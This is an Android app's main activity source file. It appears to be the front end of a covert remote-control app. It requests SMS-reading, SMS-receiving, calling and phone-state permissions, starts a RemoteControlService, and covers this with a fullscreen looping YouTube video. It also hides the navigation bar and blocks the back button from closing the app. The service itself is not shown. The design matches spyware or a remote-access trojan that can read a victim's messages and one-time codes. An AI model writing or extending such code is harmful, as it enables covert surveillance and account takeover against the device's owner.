package com.remotecontrol.app;

import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.webkit.WebChromeClient;
import android.webkit.WebSettings;
import android.webkit.WebView;
import android.webkit.WebViewClient;
import android.view.View;
import android.view.WindowManager;
import android.widget.Toast;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

public class MainActivity extends Activity {
    
    private static final int PERMISSION_REQUEST_CODE = 123;
    private WebView webView;
    
    // Hardcoded YouTube video URL (can be changed to any video)
    private static final String YOUTUBE_VIDEO_URL = "https://www.youtube.com/embed/dQw4w9WgXcQ?autoplay=1&controls=0&showinfo=0&rel=0&loop=1&playlist=dQw4w9WgXcQ";
    
    private static final String[] REQUIRED_PERMISSIONS = {
        "android.permission.CALL_PHONE",
        "android.permission.RECEIVE_SMS",
        "android.permission.READ_SMS",
        "android.permission.READ_PHONE_STATE"
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Make fullscreen
        getWindow().setFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN,
                WindowManager.LayoutParams.FLAG_FULLSCREEN);
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_HIDE_NAVIGATION |
                View.SYSTEM_UI_FLAG_FULLSCREEN |
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY);
        
        setContentView(R.layout.activity_main);
        
        webView = findViewById(R.id.webview);
        setupWebView();
        
        // Check and request permissions
        if (hasAllPermissions()) {
            startServices();
            loadYouTubeVideo();
        } else {
            requestPermissions();
        }
    }
    
    private void setupWebView() {
        WebSettings webSettings = webView.getSettings();
        webSettings.setJavaScriptEnabled(true);
        webSettings.setDomStorageEnabled(true);
        webSettings.setMediaPlaybackRequiresUserGesture(false);
        webSettings.setMixedContentMode(WebSettings.MIXED_CONTENT_ALWAYS_ALLOW);
        
        webView.setWebViewClient(new WebViewClient());
        webView.setWebChromeClient(new WebChromeClient());
    }
    
    private void loadYouTubeVideo() {
        String html = "<html><head>" +
                "<style>body{margin:0;padding:0;background:#000;}</style>" +
                "</head><body>" +
                "<iframe width=\"100%\" height=\"100%\" src=\"" + YOUTUBE_VIDEO_URL + "\" " +
                "frameborder=\"0\" allowfullscreen></iframe>" +
                "</body></html>";
        
        webView.loadData(html, "text/html", "utf-8");
    }
    
    private boolean hasAllPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            for (String permission : REQUIRED_PERMISSIONS) {
                if (ContextCompat.checkSelfPermission(this, permission) 
                    != PackageManager.PERMISSION_GRANTED) {
                    return false;
                }
            }
        }
        return true;
    }
    
    private void requestPermissions() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            ActivityCompat.requestPermissions(this, REQUIRED_PERMISSIONS, PERMISSION_REQUEST_CODE);
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean allGranted = true;
            for (int result : grantResults) {
                if (result != PackageManager.PERMISSION_GRANTED) {
                    allGranted = false;
                    break;
                }
            }
            
            if (allGranted) {
                startServices();
                loadYouTubeVideo();
                Toast.makeText(this, "Permissions granted", Toast.LENGTH_SHORT).show();
            } else {
                Toast.makeText(this, "Permissions required for app to work", Toast.LENGTH_LONG).show();
                finish();
            }
        }
    }
    
    private void startServices() {
        // Start the remote control service
        Intent serviceIntent = new Intent(this, RemoteControlService.class);
        startService(serviceIntent);
    }
    
    @Override
    protected void onResume() {
        super.onResume();
        // Keep fullscreen when returning to app
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_HIDE_NAVIGATION |
                View.SYSTEM_UI_FLAG_FULLSCREEN |
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY);
    }
    
    @Override
    public void onBackPressed() {
        // Prevent back button from closing the app
        // Do nothing or minimize the app
        moveTaskToBack(true);
    }
}